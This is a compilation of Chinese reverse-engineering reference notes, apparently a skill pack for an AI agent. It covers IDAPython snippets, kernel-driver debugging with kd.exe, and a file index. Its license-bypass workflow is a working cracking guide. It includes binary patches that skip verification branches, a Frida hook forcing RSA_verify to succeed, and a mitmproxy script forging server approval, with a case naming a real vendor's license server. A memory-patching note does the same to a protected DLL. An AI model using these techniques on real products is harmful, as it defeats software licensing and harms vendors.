qword_val = ida_bytes.get_qword(addr)
buf = ida_bytes.get_bytes(addr, 16)

# 写入字节 (Patch)
ida_bytes.patch_byte(addr, 0x90)       # NOP
ida_bytes.patch_dword(addr, 0x90909090)  # 4x NOP
ida_bytes.patch_bytes(addr, b"\x90\x90")

# 批量 NOP
for i in range(length):
    ida_bytes.patch_byte(addr + i, 0x90)
```

## 段信息

```python
for seg in idautils.Segments():
    name = idc.get_segm_name(seg)
    start = idc.get_segm_start(seg)
    end = idc.get_segm_end(seg)
    size = end - start
    print(f"{name:10s}  0x{start:x}-0x{end:x}  ({size} bytes)")
```

## 导入/导出表

```python
# 导入表
nimps = idaapi.get_import_module_qty()
for i in range(nimps):
    name = idaapi.get_import_module_name(i)
    def cb(ea, name, ord):
        print(f"  {name or f'ord:{ord}'} @ 0x{ea:x}")
        return True
    idaapi.enum_import_names(i, cb)

# 导出表
for i, (ea, name, ord) in enumerate(idautils.Entries()):
    print(f"  0x{ea:x}  {name}  ord={ord}")
```

## 函数调用图

```python
def get_callers(func_ea):
    callers = []
    for xref in idautils.XrefsTo(func_ea):
        if xref.type == ida_xref.fl_CN or xref.type == ida_xref.fl_CF:
            caller_func = ida_funcs.get_func(xref.frm)
            if caller_func:
                callers.append(caller_func.start_ea)
    return callers

def get_callees(func_ea):
    callees = []
    func = ida_funcs.get_func(func_ea)
    if not func:
        return callees
    for head in idautils.Heads(func.start_ea, func.end_ea):
        if idc.is_call_insn(head):
            for xref in idautils.XrefsFrom(head):
                if xref.type == ida_xref.fl_CN or xref.type == ida_xref.fl_CF:
                    callees.append(xref.to)
    return callees
```

## 导出函数列表到 CSV

```python
import csv

with open("C:/tmp/ida_functions.csv", "w", newline="") as f:
    w = csv.writer(f)
    w.writerow(["address", "name", "size", "calls_to", "calls_from"])
    for func_ea in idautils.Functions():
        name = idc.get_func_name(func_ea)
        func = ida_funcs.get_func(func_ea)
        size = func.size() if func else 0
        n_callees = len(get_callees(func_ea))
        n_callers = len(get_callers(func_ea))
        w.writerow([f"0x{func_ea:x}", name, size, n_callees, n_callers])

print("Exported to C:/tmp/ida_functions.csv")
idc.qexit(0)
```

## Headless 运行模板（IDA headless）

```python
# 由 IDA headless 加载本脚本，或直接在 IDA headless 初始化后粘贴逻辑


import idc
import idautils
import idaapi

idaapi.auto_wait()

with open(output_file, "w", encoding="utf-8") as f:
    for func_ea in idautils.Functions():
        name = idc.get_func_name(func_ea)
        f.write(f"0x{func_ea:x}  {name}\n")

print(f"Done: {output_file}")
```

> 若脚本在 **已由 IDA headless 打开的数据库内**运行，可省略再次 `IDA headless(...)`，但仍建议用 `hi.import_module` 取得的模块引用。

## Patch 模板

```python
# ARM64 条件跳转 → 无条件跳转
# tbnz w8, #0, addr  →  b addr
def patch_tbnz_to_b(addr, target):
    # b encoding: 0x14 + offset(26 bits)
    offset = (target - addr) >> 2
    insn = 0x14000000 | (offset & 0x03FFFFFF)
    ida_bytes.patch_dword(addr, insn)
    print(f"Patched 0x{addr:x} → b 0x{target:x}")

# x86 NOP
def nop_range(addr, length):
    for i in range(length):
        ida_bytes.patch_byte(addr + i, 0x90)
    print(f"NOPped 0x{addr:x} ({length} bytes)")

# 函数返回 1 (ARM64)
def patch_return_true(addr):
    # mov w0, #1; ret
    ida_bytes.patch_dword(addr, 0x52800020)      # mov w0, #1
    ida_bytes.patch_dword(addr + 4, 0xD65F03C0)  # ret
    print(f"Patched return true at 0x{addr:x}")
```

<!-- from index.md -->
# skill-native references index

知识按需读，模型自主判断，不作为硬性规则。共 69 个文件。

**职责边界**：仅 native/二进制层——PE/ELF/Mach-O、反调试、壳、驱动、shellcode、Frida 通用 API 与 Interceptor。Android APK / Java Bridge 归 `skill-android`；本目录中的 `android-*` 文件聚焦 native 层（.so / shellcode），移动端整体流程见 `skill-android`。

- android-arm64-shellcode-analysis.md
- android-shellcode-analysis.md
- anti-debug-methodology.md
- anti-frida-workarounds.md
- apk-signature-verification.md
- arm64-reverse-methodology.md
- arm64-string-xref-search.md
- bypass-case-bt-kami.md
- bypass-case-cpu-render-shellcode.md
- bypass-case-gh-loader-aimbot.md
- bypass-case-tusi-netease.md
- code-obfuscation-deobfuscation.md
- commercial-hardening-standards.md
- crypto-analysis-methodology.md
- crypto-validation-patterns.md
- custom-xor-cipher-reversal.md
- dll-injection-runtime-patching.md
- dynamic-analysis-frida.md
- dynamic-analysis.md
- ecdlp-pollard-rho.md
- ecdlp-solving.md
- ecdlp-special-cases.md
- elf-got-patcher.md
- elvmp-analysis-workflow.md
- firmware-analysis-methodology.md
- firmware-eeprom-analysis.md
- frida-17x-android-compatible.md
- frida-17x-api.md
- frida-hook-templates.md
- frida-native-shell-tricks.md
- game-security-methodology.md
- gh-loader-anti-frida-case.md
- ghidra-headless-workflow.md
- ghidra-python-reference.md
- glibc-2.35-heap-exploitation.md
- glibc-2.35-tcache-exploitation.md
- heap-ctf-patterns.md
- heap-exploitation-methodology.md
- idapython-conventions.md
- idapython-reference.md
- kernel-driver-analysis.md
- license-bypass-workflow.md
- memory-patchcode-bypass.md
- model-decryption-key-capture.md
- native-casebook.md
- native-principles.md
- nbg-android-shellcode-case.md
- packer-handling.md
- pe-loader-dll-injection.md
- pe-memory-dump-reconstruction.md
- pe-payload-extraction.md
- process-patch-reference.md
- protection-detection-methodology.md
- r2pipe-reference.md
- radare2-plugin-recommendations.md
- radare2-windows-setup.md
- radare2-workflow.md
- sample-intake-playbook.md
- self-extracting-shellscript-analysis.md
- uaf-tcache-count-corruption.md
- unicorn-templates.md
- verification-patterns.md
- vmp-elf-protection.md
- vmp-pe-fast-triage.md
- vmp-pe-frida-windows.md
- windows-av-edr-evasion.md
- windows-compat-pitfalls.md
- windows-driver-crypto-extraction.md
- zygisk-module-license-bypass.md

<!-- from kernel-driver-analysis.md -->
# Windows 内核驱动逆向分析 — 双机调试方案

> 当分析目标为 Windows 内核驱动（.sys），且 IDA 静态分析因 VMProtect 等混淆无法推进时，
> 使用双机调试（kd.exe）进行运行时反汇编、内存 dump 和动态追踪。
> 本文档为 IDA 调试器和 Frida 之后的第三梯队方案。

---

## 触发条件

1. 目标是 Windows 内核驱动（.sys 文件）
2. IDA 静态分析受阻：VMProtect/Themida 混淆段导致 idat 自动分析卡死
3. 需要读取驱动运行时数据（全局变量、迷宫/配置等）
4. 需要在运行时反汇编混淆段代码（VMP 段中的常量和逻辑）

---

## 1. 环境搭建

### 1.1 传输方式选择

| 方式 | 配置 | 优点 | 缺点 | 推荐优先级 |
|------|------|------|------|-----------|
| **NET** | `bcdedit /dbgsettings net hostip:<IP> port:<PORT>` | 稳定、速度快、VMware 兼容好 | 需要 host IP | **首选** |
| Serial | VMware 虚拟串口 → named pipe | 传统方案 | VMware 虚拟串口常 `CM_PROB_PHANTOM`，Windows 不枚举 COM | 不推荐 |
| USB | `bcdedit /dbgsettings usb targetname:<NAME>` | 不占网络 | 需要 USB 3.0 xHCI | 备选 |

**首选 NET 传输**。串口在 VMware 中失败率极高（虚拟串口设备不被 Windows 枚举）。

### 1.2 VM 配置步骤

```powershell
# 在 Guest 中执行（以管理员身份）
bcdedit /debug on
bcdedit /dbgsettings net hostip:192.168.23.1 port:50000
bcdedit /testsigning on        # 允许加载测试签名驱动
# 记录输出的密钥，如: 3fgg23d4catea.6mn3dl1pdlvu.kbg3vx65h3n7.2de68002igqj5

# 重启后生效
shutdown /r /t 0
```

### 1.3 Host 端 kd.exe 获取

从 WinDbg Store 版提取 kd.exe 及依赖 DLL：

```powershell
# WinDbg Store 版安装路径（版本号可能不同）
$windbg_dir = "$env:LOCALAPPDATA\Microsoft\WinDbg_1.2603.20001.0_x64__8wekyb3d8bbwe\amd64"

# 必须复制的文件（kd.exe 运行依赖）
kd.exe, dbgeng.dll, dbgcore.dll, dbghelp.dll, dbi.dll, ext.dll, 
dbgmodel.dll, symsrv.dll, srcsrv.dll, symbolengine.dll
```

**注意**：kd 扩展 DLL（kdexts.dll, kext.dll, exts.dll）从 Store 版复制后可能加载失败，导致 `!drvobj` 等扩展命令不可用。但内置命令（`u`, `db`, `dp`, `lm`, `bp`, `g`, `qd`）正常。

### 1.4 测试驱动签名

```powershell
# 创建测试证书
makecert -r -pe -ss PrivateCertStore -n "CN=TestDriver" TestDriver.cer

# 签名驱动
signtool sign /s PrivateCertStore /n TestDriver /t http://timestamp.digicert.com Target.sys

# 将证书和驱动复制到 VM
vmrun copyFileFromHostToGuest <vmx> <local> <guest_path>
# 在 VM 中导入证书到"受信任的根证书颁发机构"
```

---

## 2. kd 会话封装

### 2.1 核心挑战

| 挑战 | 原因 | 解决方案 |
|------|------|---------|
| kd 输出不可从 stdout 读 | kd 使用控制台 I/O，不是 stdout | 用 `.logopen`/`.logclose` 写文件 |
| 发送 break 信号 | NET 模式不自动 break | `AttachConsole` + `GenerateConsoleCtrlEvent(CTRL_C)` |
| 地址格式 | kd 用反引号 `` ` `` 分隔高位 | Python 中用 `chr(96)` 拼接 |
| 进程残留 | kd 异常退出后端口被占用 | 每次会话前后 `taskkill /f /im kd.exe` |
| VM 冻结 | kd break 后 VM 完全冻结 | 分析完必须 `g` 恢复 + `qd` 断开 |

### 2.2 kd_helper.py 封装模式

```python
import subprocess, time, os, ctypes

class KDSession:
    """kd.exe 双机调试会话封装"""
    
    def __init__(self, kd_path, port=50000, key=None, log_dir=None):
        self.kd_path = kd_path
        self.port = port
        self.key = key
        self.log_file = os.path.join(log_dir, 'kd_log.txt') if log_dir else None
    
    def _start_kd(self):
        """启动 kd 子进程 (CREATE_NEW_CONSOLE)"""
        cmd = [self.kd_path, f'-k net:port={self.port},key={self.key}']
        # 必须用 CREATE_NEW_CONSOLE (0x10)，否则 AttachConsole 失败
        self.proc = subprocess.Popen(cmd, creationflags=0x10,
                                     stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        time.sleep(3)  # 等待连接
    
    def _send_break(self):
        """通过 AttachConsole + Ctrl+C 发送 break"""
        ctypes.windll.kernel32.SetConsoleCtrlHandler(None, True)  # 屏蔽本进程
        ctypes.windll.kernel32.FreeConsole()
        ctypes.windll.kernel32.AttachConsole(self.proc.pid)
        ctypes.windll.kernel32.GenerateConsoleCtrlEvent(0, 0)  # CTRL_C_EVENT
        time.sleep(3)
        ctypes.windll.kernel32.FreeConsole()
        ctypes.windll.kernel32.SetConsoleCtrlHandler(None, False)
    
    def exec_commands(self, commands, cmd_delay=3):
        """执行命令列表，返回输出文本"""
        self._start_kd()
        self._send_break()
        
        # 构建命令序列: 打开日志 → 执行命令 → 关闭日志 → 恢复 VM → 断开
        all_cmds = [f'.logopen "{self.log_file}"'] + commands + ['.logclose', 'g', 'qd']
        
        # 逐行写入 kd 的 stdin
        for cmd in all_cmds:
            self.proc.stdin.write(cmd + '\n')
            self.proc.stdin.flush()
            time.sleep(cmd_delay if cmd not in ('g', 'qd', f'.logopen "{self.log_file}"', '.logclose') else 1)
        
        # 等待 kd 进程结束
        try:
            self.proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            self.proc.kill()
        
        # 读取日志输出
        if self.log_file and os.path.isfile(self.log_file):
            with open(self.log_file, 'r', encoding='utf-8', errors='replace') as f:
                return f.read()
        return ''
    
    def cleanup(self):
        """清理残留 kd 进程"""
        try:
            if self.proc and self.proc.poll() is None:
                self.proc.kill()
        except Exception:
            pass
        # 确保没有残留 kd 进程占用端口
        subprocess.run('taskkill /f /im kd.exe', shell=True, capture_output=True)
```

### 2.3 地址格式

kd 要求地址用反引号 `` ` `` 分隔高位和低位：

```python
def kd_addr(addr_hex):
    """格式化地址为 kd 格式: fffff806`99810000"""
    return addr_hex[:8] + chr(96) + addr_hex[8:]
```

**禁止** 用反斜杠转义（`\`` ），kd 不认。

---

## 3. 驱动运行时分析流程

### 3.1 获取驱动基址

```python
# 方法1: kd 命令
commands = ['lm m Shadow*']  # 模糊匹配模块名

# 方法2: 如果 lm 匹配不到（模块名可能不同），编译枚举工具部署到 VM
# 用 EnumDeviceDrivers() API 枚举所有驱动基址
# 编译: cl /MT enum_drv.c → 部署到 VM → vmrun runProgramInGuest
```

**经验**：`lm m <name>` 对某些驱动匹配不到（内部 PE 名与文件名不同）。`EnumDeviceDrivers` API 更可靠。

### 3.2 反汇编驱动代码

```python
base = kd_addr('fffff80699810000')  # 替换为实际基址
commands = [
    f'u {base}+0x33C8 L40',  # 反汇编 IOCTL 入口
]
```

### 3.3 读取内存

```python
# 读取指针
commands = [f'dp {base}+0x50B8 L1']  # 读迷宫指针

# 读取数据块
commands = [f'db {maze_ptr} L1D8']  # dump 472 字节迷宫数据

# 读取 DWORD 数组 (IAT)
commands = [f'dp {base}+0x4000 L20']  # 读 32 个指针
```

### 3.4 符号解析

```python
# 用 ln 命令将地址解析为符号名
commands = [f'ln fffff806{chr(96)}7e145530']
# 输出: nt!MmGetSystemRoutineAddress
```

---

## 4. VMProtect 混淆驱动分析方法

### 4.1 问题

VMProtect 将原始代码虚拟化到 `.(\a` 段（通常 4MB+），IDA 自动分析会无限卡住。

### 4.2 解决策略

| 策略 | 方法 | 适用场景 |
|------|------|---------|
| **PE 文件常量搜索** | `struct.pack('<I', value)` + `data.find()` 搜索文件二进制 | 找 IOCTL code、magic 常量、算法参数 |
| **运行时反汇编** | kd `u` 命令反汇编运行时代码（已解压） | 看 .text 段非混淆部分 |
| **运行时内存 dump** | kd `db`/`dp` 读全局变量和数据 | 读迷宫、配置、编码表 |
| **间接调用追踪** | 分析 XOR 解密分发表 | 理解 .text→VMP 调用链 |

### 4.3 PE 文件常量搜索模板

```python
import struct

with open(pe_path, 'rb') as f:
    data = f.read()

# 搜索 DWORD 常量
target = struct.pack('<I', 0xDEAD1337)
pos = data.find(target)
if pos != -1:
    # dump 上下文
    context = data[pos-32:pos+48]
    # 手工反汇编关键指令
```

**关键**：VMP 段中的常量（IOCTL code、magic number、算法参数）**不会被虚拟化**，它们以明文形式存在于 PE 文件中。搜索文件比搜索内存更可靠。

### 4.4 XOR 解密分发表分析

VMProtect 驱动的 .text 段通常有一个 XOR 解密层：

```asm
; base+0x33E8: IOCTL 入口
mov eax, [r8]              ; 从 IRSP 取加密参数
and r11d, 0xFFFFFFF8       ; 对齐
mov r8, [rax+r10]          ; 加载加密函数指针
movzx edx, byte [rcx+rax+3] ; 提取 XOR key
xor r9, r8                 ; XOR 解密得到真实地址
call base+0x35A0           ; → 跳入 VMP 段执行
```

**分析路径**：`.text` 入口 → 提取加密指针 → XOR 解密 → 调用 VMP 段。VMP 段内才是真正的逻辑。

---

## 5. 常见坑和解决方案

### 5.1 VMware 串口不工作

**现象**：VMware 添加虚拟串口后，Windows 设备管理器显示 `CM_PROB_PHANTOM`，`mode com1` 报错。

**原因**：VMware 虚拟串口设备不被 Windows PnP 枚举。

**解决**：切换到 NET 传输（`bcdedit /dbgsettings net`）。

### 5.2 kd 扩展命令不可用

**现象**：`!drvobj`, `!sysinfo`, `!devnode` 等扩展命令报错。

**原因**：从 WinDbg Store 版复制的扩展 DLL 不完整。

**解决**：改用内置命令：
- `lm m <pattern>` 替代 `!drvobj`（枚举模块）
- `u <addr>` 反汇编（替代 `!disasm`）
- `dp/db/dd` 读内存（替代 `!address`）

### 5.3 kd 连接后 VM 冻结

**现象**：kd break 后 VM 完全无响应，`vmrun runProgramInGuest` 超时。

**原因**：内核调试 break 会冻结整个 VM。

**解决**：分析完必须执行 `g`（恢复执行）+ `qd`（断开调试）。

### 5.4 kd 输出读不到

**现象**：`subprocess.PIPE` 读 stdout 为空。

**原因**：kd 使用 Windows Console API（`WriteConsoleOutput`），不走 stdout。

**解决**：用 `.logopen <file>` 将输出重定向到文件，分析完用 `.logclose`。

### 5.5 AttachConsole 失败 (Error 5)

**现象**：`AttachConsole(kd_pid)` 返回 Access Denied。

**原因**：kd 进程尚未完成控制台初始化。

**解决**：等待 kd 连接稳定（`sleep(3)`）后再 AttachConsole。

### 5.6 Python 地址反引号

**现象**：kd 命令 `dp fffff806\`99810000` 报语法错误。

**原因**：Python 反斜杠转义 `` \` `` 不是 kd 需要的反引号。

**解决**：用 `chr(96)` 生成反引号字符。

```python
# 正确
addr = 'fffff806' + chr(96) + '99810000'

# 错误
addr = 'fffff806`99810000'  # Python 可能解析异常
```

### 5.7 VM 重启后锁屏

**现象**：VM 重启后停在锁屏界面，`vmrun runProgramInGuest` 无法执行。

**解决**：配置自动登录：
```
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AutoAdminLogon /t REG_SZ /d 1
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName /t REG_SZ /d crack
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword /t REG_SZ /d <password>
```

### 5.8 驱动未自动加载

**现象**：VM 重启后驱动不存在。

**解决**：手动加载：
```cmd
sc create <name> type=kernel binPath=<path> start=demand
sc start <name>
```

---

## 6. IOCTL 分析技巧

### 6.1 从 IAT 推导通信机制

内核驱动的 IAT（导入地址表）直接暴露其功能：

| API 组合 | 推导的通信机制 |
|---------|-------------|
| `ZwOpenEvent` + `ZwSetEvent` | 命名事件通信 |
| `KeReleaseSemaphore` | 命名信号量通信 |
| `KeStackAttachProcess` + `PsGetProcessPeb` | 访问 R3 进程的 PEB/TEB |
| `ObReferenceObjectByName` | 通过名称查找内核对象 |
| `ProbeForRead` + `ProbeForWrite` | 验证 R3 指针（IOCTL 输入输出） |
| `IofCompleteRequest` | IRP 处理完成 |

### 6.2 IOCTL Code 搜索

从 PE 文件 VMP 段搜索 IOCTL code：

```python
# CTL_CODE 宏: DeviceType(16bit) | Access(2bit) | Function(12bit) | Method(2bit)
# 常见格式: 0x8001xxxx
for code in [0x80012004, 0x80012008, 0x8001200C]:
    target = struct.pack('<I', code)
    pos = data.find(target)
    if pos != -1:
        # 找到后 dump 上下文，手工反汇编 cmp 指令
```

### 6.3 Checksum 算法定位

在 VMP 段搜索特征常量（如 `0xDEAD1337`），然后反推上下文：

```
xor edx, eax           ; x ^ y
xor edx, 0xDEAD1337    ; ^ magic
cmp [r14+8], edx       ; verify checksum
```

---

## 7. 工具部署清单

| 工具 | 用途 | 来源 |
|------|------|------|
| `enum_drv.exe` | 枚举驱动基址 | 编译: `cl /MT enum_drv.c`（/MT 静态链接避免 UCRT 依赖） |
| `kd_helper.py` | kd 会话封装 | 纯 Python，见 §2.2 模板 |
| `test_sign.bat` | 测试签名驱动 | makecert + signtool |
| `detect_kernel_debug_env.py` | 双机调试环境自动检测 | `scripts/detect_kernel_debug_env.py --output env.json` |
| `vm_login.py` | VM 登录管理（密码安全隔离） | `scripts/vm_login.py --login/--status/--encrypt-password` |

**编译注意**：部署到 VM 的工具必须用 `/MT` 静态链接，VM 中可能缺少 UCRT 运行时。

<!-- from license-bypass-workflow.md -->
# 卡密/License 验证绕过工作流

## 常见验证架构

```
┌─────────────┐    HTTP POST (form-urlencoded)    ┌──────────────────┐
│  目标程序    │  ────────────────────────────►    │  验证服务器       │
│  (客户端)    │  ◄────────────────────────────    │  (远程)           │
│             │    JSON response (RSA signed)      └──────────────────┘
│  请求参数:   │
│  - token    │         RSA 签名验证 (内嵌公钥)
│  - imei     │
│  - device_id│
│             │
│  本地存储:   │
│  config.json / *.card / offset.txt
└─────────────┘
```

## 分析步骤

### 第一步：信息收集

```bash
# 1. 提取所有字符串
rafind2 -s "http" target      # 找验证服务器 URL
rafind2 -s "token" target     # 找 token 相关
rafind2 -s "auth" target      # 找认证逻辑
rafind2 -s "key" target       # 找密钥相关
rafind2 -s "expire" target    # 找过期时间
rafind2 -s "verify" target    # 找验证函数
rafind2 -s "config" target    # 找配置文件路径
rafind2 -s "license" target   # 找 license 相关

# 2. 提取 PEM 公钥
grep -boa "BEGIN PUBLIC KEY" target  # 定位公钥偏移
# 从偏移位置提取完整 PEM 块

# 3. 找 POST/HTTP 构造
rafind2 -s "POST" target
rafind2 -s "Content-Type" target
rafind2 -s "HTTP/1.1" target
```

### 第二步：验证流程定位

#### 关键字符串 xref 追踪法

```
1. rafind2 找到字符串偏移
2. r2 -q -c 'aaa; axt @ 0xOFFSET' 找引用代码
3. 从引用代码反汇编上下文，理解验证逻辑
4. 识别：请求构造 → 服务器通信 → 响应解析 → 签名验证 → 结果分支
```

#### 典型验证函数特征

| 特征 | 说明 |
|------|------|
| RSA 公钥加载 | `adrp x1, key_addr; bl PEM_load` |
| HTTP POST 构造 | `Content-Type: application/x-www-form-urlencoded` |
| JSON 解析 | nlohmann/json (`"token"`, `"expire"`, `"sign"`) |
| 签名验证 | `RSA_verify` 或自定义验证函数 |
| 结果分支 | `tbz w0, #0, fail_label` / `cbz w0, fail_label` |

### 第三步：绕过方案选择

#### 方案 A：配置文件/偏移文件劫持（最简单）

**原理**：程序读取本地配置文件决定是否跳过验证。

```bash
# 找配置文件路径
rafind2 -s ".json" target
rafind2 -s ".card" target
rafind2 -s ".txt" target
rafind2 -s "config" target
rafind2 -s "offset" target

# 分析配置文件格式（看 sscanf/fscanf 的格式字符串）
rafind2 -s "%llx" target
rafind2 -s "%s" target
rafind2 -s "%d" target
```

**常见绕过**：
- 写入 `offset.txt` 使 bit 0 = 1（跳过验证分支）
- 写入伪造的 config.json（包含有效 token）
- 创建空的 license 文件

#### 方案 B：二进制 Patch（确定性绕过）

**原理**：NOP 掉验证分支跳转，或改为无条件跳转。

```
# 在 r2 中 patch
r2 -q -c '
s 0xADDR_OF_BRANCH;    # 跳转指令地址
wao nop;               # NOP 掉
w -                    # 保存
' target

# 常见 patch 模式：
# tbz w0, #0, fail  → nop        (强制通过)
# b.ne fail          → nop        (强制通过)
# cbz w0, fail       → nop        (强制通过)
# bl RSA_verify      → mov w0, 1  (强制返回成功)
```

**在 IDA 中 patch**：
1. 找到验证分支地址
2. Edit → Patch program → Assemble
3. 输入 `nop` 或 `mov w0, #1`

#### 方案 C：Frida Hook（动态绕过）

```javascript
// Hook RSA 验证函数
// Frida 17.x API: 先 getModuleByName 再 getExportByName
const rsaModule = Process.getModuleByName("libcrypto.so");
Interceptor.attach(rsaModule.getExportByName("RSA_verify"), {
    onLeave: function(retval) {
        retval.replace(1);  // 强制返回验证成功
    }
});

// Hook HTTP 请求构造
Interceptor.attach(ptr("0xADDR"), {
    onEnter: function(args) {
        // 修改请求参数或拦截请求
    }
});

// Hook 结果检查函数
Interceptor.attach(ptr("0xVERIFY_FUNC"), {
    onLeave: function(retval) {
        retval.replace(1);  // 强制返回成功
    }
});
```

#### 方案 D：本地代理劫持（中间人）

**原理**：拦截对验证服务器的请求，返回伪造的成功响应。

```python
# 伪代码
from mitmproxy import http

def response(flow: http.HTTPFlow):
    if "verification-server.com" in flow.request.pretty_url:
        flow.response = http.Response.make(
            200,
            '{"status":1,"token":"...","expire":"2099-12-31","sign":"..."}',
            {"Content-Type": "application/json"}
        )
```

配合 `/etc/hosts` 或 iptables 将验证域名指向本地。

### 第四步：验证绕过效果

```bash
# 1. 运行目标程序，观察是否跳过验证
# 2. 检查功能是否正常激活
# 3. 如果有时间限制，验证是否仍然生效
```

## 关键地址记录格式

分析完成后，记录以下信息供后续使用。以下是一个真实案例的记录示例（来自 bt 内核卡密验证绕过）：

```
目标文件: lib/arm64-v8a/libsec.so
架构: ARM64
验证服务器: https://api.bt.cn/api/v1/license/check
RSA 公钥偏移: 0x4A230 (PEM 格式, BEGIN PUBLIC KEY)
验证函数地址: 0x401200 (verify_license)
分支跳转地址: 0x401234 (tbnz w8, #0, 0x401300 → 改为 b 0x401300)
配置文件路径: /www/server/panel/config/config.json
请求参数: token, imei, device_id, timestamp
响应格式: JSON {status: 1, token: "...", expire: 1234567890, sign: "RSA签名"}
```

> 分析新目标时，将上述示例替换为实际值。每个字段必须来自工具输出（IDA 反汇编、r2 字符串搜索、网络抓包），禁止凭推测填写。

## 实战案例

详细案例分析见 `bypass-case-bt-kami.md`（Android ARM64 宝塔内核卡密验证绕过），涵盖：
- RSA-1024 签名验证的完整调用链追踪
- 条件分支 patch vs 函数体 patch 的风险对比
- bl 指令编码错误导致 Bus error 的诊断
- x8 寄存器在函数入口 vs 内部的值变化陷阱

## 已知陷阱

1. **RSA 公钥可能是 RSA-1024（弱密钥）**：可以尝试因式分解
2. **验证可能有两层**：外层检查 HTTP 状态码，内层检查 RSA 签名，都要绕过
3. **配置文件可能有 checksum**：修改后需要更新校验值
4. **二进制可能有 anti-tamper**：修改后校验自身哈希，需要 patch 校验逻辑
5. **offset 文件的 bit 0 语义**：不同程序含义不同，需要通过反汇编确认
6. **⚠️ ARM64 bl 编码差 1 条指令 = Bus error**：手动构造 `bl` 补丁时，imm26 偏移计算必须精确到指令级。差 1 条指令（4 字节）会跳到指令中间，导致 Bus error。修复方法：用 Python 验证 `bl` 编码 — 读取补丁字节，解码 imm26，计算目标地址，确认等于预期函数入口。示例：
   ```python
   import struct
   bl_bytes = patch[bl_offset:bl_offset+4]
   val = struct.unpack('<I', bl_bytes)[0]
   imm26 = val & 0x3FFFFFF
   if imm26 & (1<<25): imm26 -= (1<<26)
   target = patch_addr + imm26 * 4
   assert target == expected_func_addr, f"bl 目标错误: {hex(target)} != {hex(expected_func_addr)}"
   ```
7. **⚠️ 函数替换补丁的调用约定**：替换整个验证函数时，必须确认调用者如何传参（x0-x7）和读取返回值。典型模式：调用者用 `x8` 传结构体指针，补丁需要 `mov x9, x8; ...; strb w0, [x9]` 设置结果标志位。不确认调用约定就写补丁会导致静默错误或崩溃。

8. **⚠️ 不要替换验证函数，改 patch 调用者的分支**：当验证函数有复杂内部逻辑（stack canary、多层调用、结构体初始化）时，替换函数体极其脆弱。正确做法是找到调用者中的条件分支（`tbnz`/`tbz`/`cbz`/`cbnz`），将其改为无条件跳转（`b`），跳过验证函数调用。这比修改验证函数本身安全得多，因为不需要理解函数内部的调用约定和结构体布局。实例：v3 补丁替换 `fcn.00eb0254` 导致 Segfault（x8 被 canary 覆盖不是结构体指针），v4 改为 patch 调用者的 2 条 `tbnz`/`tbz` 分支为 `b`，完美绕过。

9. **⚠️ ARM64 条件分支转无条件跳转编码**：将 `tbnz`/`tbz` 改为无条件 `b` 时，需要计算正确的 imm26 偏移。编码公式：`encoding = (0x5 << 26) | ((target - addr) // 4 & 0x3FFFFFF)`。验证方法：用 Python 读取补丁字节，解码 imm26，计算目标地址确认等于预期。不要凭直觉计算偏移——差 1 条指令就会崩溃。
8. **⚠️ Windows Python 路径陷阱**：`execute_code` 用 Windows Python（`C:/` 路径），`terminal` 用 git-bash（`/tmp/` 路径）。在 `execute_code` 中读取文件时，用 Windows 绝对路径（如 `C:/Users/Administrator/Downloads/target.exe`），不要用 `/tmp/`。验证补丁时，在 `terminal` 中用 `r2 -q -c "pd N @ ADDR" patched_file` 确认反汇编结果。

## 补丁验证清单

完成补丁后，**必须**执行以下验证步骤：

```bash
# 1. ELF 完整性检查
file patched_file          # 确认仍是有效 ELF
md5sum original patched    # 确认只有补丁区域变化

# 2. 补丁指令反汇编验证
r2 -q -c "pd N @ PATCH_ADDR" patched_file  # 逐条确认指令正确

# 3. bl 编码验证（如有 bl 指令）
python3 -c "
import struct
data = open('patched_file','rb').read()
for bl_offset in [0x10]:  # bl 在补丁中的偏移
    addr = PATCH_ADDR + bl_offset
    val = struct.unpack_from('<I', data, addr)[0]
    imm26 = val & 0x3FFFFFF
    if imm26 & (1<<25): imm26 -= (1<<26)
    target = addr + imm26 * 4
    print(f'bl @ {hex(addr)}: target={hex(target)}')
"

# 4. 在 Android 设备上测试运行
adb push patched_file /data/local/tmp/
adb shell chmod +x /data/local/tmp/patched_file
adb shell /data/local/tmp/patched_file
```

<!-- from memory-patchcode-bypass.md -->
# Memory.patchCode Bypass — When API Hooks Fail

## Problem

Some protected DLLs use **direct syscalls** or unconventional socket APIs that bypass all standard Windows API hooks:
- `send()`, `WSASend()`, `WSASendMsg()` — no trigger
- `WriteFile()`, `NtWriteFile()` — no trigger
- `TransmitFile()` — no trigger
- `accept()` never fires (connection pre-established or IOCP-based)

This was observed in a DLL running an embedded HTTP server on a TCP port (confirmed via netstat) where curl received responses but zero hooks triggered.

## Solution: Patch Response Template in Memory

Instead of intercepting the response at the API level, directly modify the data that the DLL uses to construct responses.

### Steps

1. **Identify the response pattern** in the DLL's data sections:
   ```
   frida -p <PID> -e '
   var base = null;
   Process.enumerateModules().forEach(function(m) {
       if (m.path.indexOf("TARGET_DLL") !== -1) base = m.base;
   });
   // Scan for response template
   Memory.scan(base, size, "hex_pattern", {
       onMatch: function(addr, size) { console.log("Found: " + addr); },
       onComplete: function() {}
   });
   '
   ```

2. **Patch with Memory.patchCode**:
   ```javascript
   // Example: change "false" to "true " in JSON response
   // false = 66 61 6C 73 65
   // true  = 74 72 75 65 20  (padded to same length)
   Memory.patchCode(addr.add(offset), 5, function(ptr) {
       ptr.writeByteArray([0x74, 0x72, 0x75, 0x65, 0x20]);
   });
   ```

3. **Verify** with curl/Python that the response changed.

### Key Insights

- `Memory.patchCode` works on runtime-modified data, not just static code
- The pattern `"7B 22 6F 6B 22 3A 66 61 6C 73 65"` (`{"ok":false`) may not exist as a static string — it might be constructed at runtime from smaller pieces
- However, the **component strings** (like `"false"`, `"ok"`, `"reason"`, `"not found"`) ARE present in the data section
- Patching the string values (e.g., changing `"false"` bytes to `"true "`) affects the dynamically-constructed response
- This approach is **process-lifetime only** — restart requires re-patching

### When to Use

- DLL runs an embedded HTTP server (netstat shows LISTENING port)
- All standard socket API hooks (send/WSASend/WriteFile/NtWriteFile) show zero activity
- curl/Python can reach the server and get responses
- The response contains a checkable field (like `"ok":false`)

### Frida 17.x Notes

- `Module.findExportByName()` throws `TypeError: not a function` on Windows
